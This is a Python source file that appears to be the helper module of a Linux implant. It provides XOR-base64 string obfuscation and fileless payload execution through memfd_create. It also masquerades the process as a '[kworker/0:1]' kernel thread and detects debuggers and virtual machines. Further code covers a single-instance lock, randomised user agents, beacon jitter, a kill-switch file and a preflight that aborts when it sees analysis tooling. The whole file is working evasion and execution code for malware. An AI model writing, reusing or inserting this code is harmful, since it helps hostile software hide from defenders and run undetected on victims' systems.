import os, sys, socket, ctypes, time, random, base64, hashlib, threading

_KEY = b"\x9f\x2c\xe1\x77\x4a\xb3\x0d\x55\xc8\x33\xa6\xf1\x19\x8e\x6c\x22"


def _xor(data: bytes, key: bytes = _KEY) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def obf_str(s: str) -> str:
    return base64.b64encode(_xor(s.encode())).decode()


def deobf_str(s: str) -> str:
    return _xor(base64.b64decode(s.encode())).decode()


def memfd_exec(payload: bytes, argv0=b"[kworker/0:1]") -> bool:
    if not sys.platform.startswith("linux"):
        return False
    try:
        libc = ctypes.CDLL("libc.so.6", use_errno=True)
        MFD_CLOEXEC = 0x0001
        fd = libc.memfd_create(b"kworker", MFD_CLOEXEC)
        if fd < 0:
            return False
        os.write(fd, payload)
        os.lseek(fd, 0, os.SEEK_SET)
        pid = os.fork()
        if pid == 0:
            os.dup2(fd, 0)
            os.dup2(fd, 1)
            os.dup2(fd, 2)
            try:
                os.execve("/proc/self/fd/%d" % fd, [argv0.decode()], os.environ)
            except Exception:
                os._exit(1)
        os.close(fd)
        return True
    except Exception:
        return False


def set_process_title(title: str = "[kworker/0:1]") -> None:
    try:
        with open("/proc/self/comm", "w") as f:
            f.write(title[:15])
    except Exception:
        pass
    try:
        libc = ctypes.CDLL("libc.so.6")
        libc.prctl(15, title.encode()[:15], 0, 0, 0)
    except Exception:
        pass


def is_debugged() -> bool:
    try:
        for line in open("/proc/self/status"):
            if line.startswith("TracerPid:"):
                if int(line.split()[1]) != 0:
                    return True
    except Exception:
        pass
    if sys.platform.startswith("linux"):
        try:
            libc = ctypes.CDLL("libc.so.6")
            PTRACE_TRACEME = 0
            if libc.ptrace(PTRACE_TRACEME, 0, 0, 0) != 0:
                return True
        except Exception:
            pass
    return False


def is_vm() -> bool:
    markers = []
    for p in ("/sys/class/dmi/id/product_name", "/sys/class/dmi/id/sys_vendor",
              "/sys/class/dmi/id/board_vendor", "/sys/class/dmi/id/bios_vendor"):
        try:
            markers.append(open(p).read().strip().lower())
        except Exception:
            pass
    blob = " ".join(markers)
    for v in ("virtualbox", "vmware", "qemu", "kvm", "xen", "parallels",
              "innotek", "bochs", "amazon ec2", "google compute engine"):
        if v in blob:
            return True
    try:
        import subprocess
        out = subprocess.run(["systemd-detect-virt"], capture_output=True,
                             timeout=2).stdout.decode().strip()
        if out and out != "none":
            return True
    except Exception:
        pass
    return False


class InstanceLock:
    def __init__(self, name="\0syshelper.v1.lock"):
        self.name = name
        self.sock = None

    def acquire(self) -> bool:
        try:
            self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            self.sock.bind(self.name)
            return True
        except OSError:
            return False

    def release(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


_UA_POOL = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5) Safari/605.1.15",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64) Chrome/118.0",
    "curl/8.4.0", "python-requests/2.31.0", "Wget/1.21.3",
]


def pick_ua() -> str:
    return random.choice(_UA_POOL)


def jitter_sleep(base: float, jitter: float = 0.4) -> None:
    time.sleep(base * (1 + random.random() * jitter))


class KillSwitch:
    def __init__(self, marker="/tmp/.syshelper.kill"):
        self.marker = marker

    def active(self) -> bool:
        return os.path.exists(self.marker)


def preflight(lock_name="\0syshelper.v1.lock"):
    if is_debugged():
        return False, "debugger"
    if is_vm():
        return False, "vm"
    lock = InstanceLock(lock_name)
    if not lock.acquire():
        return False, "duplicate"
    set_process_title()
    return True, lock
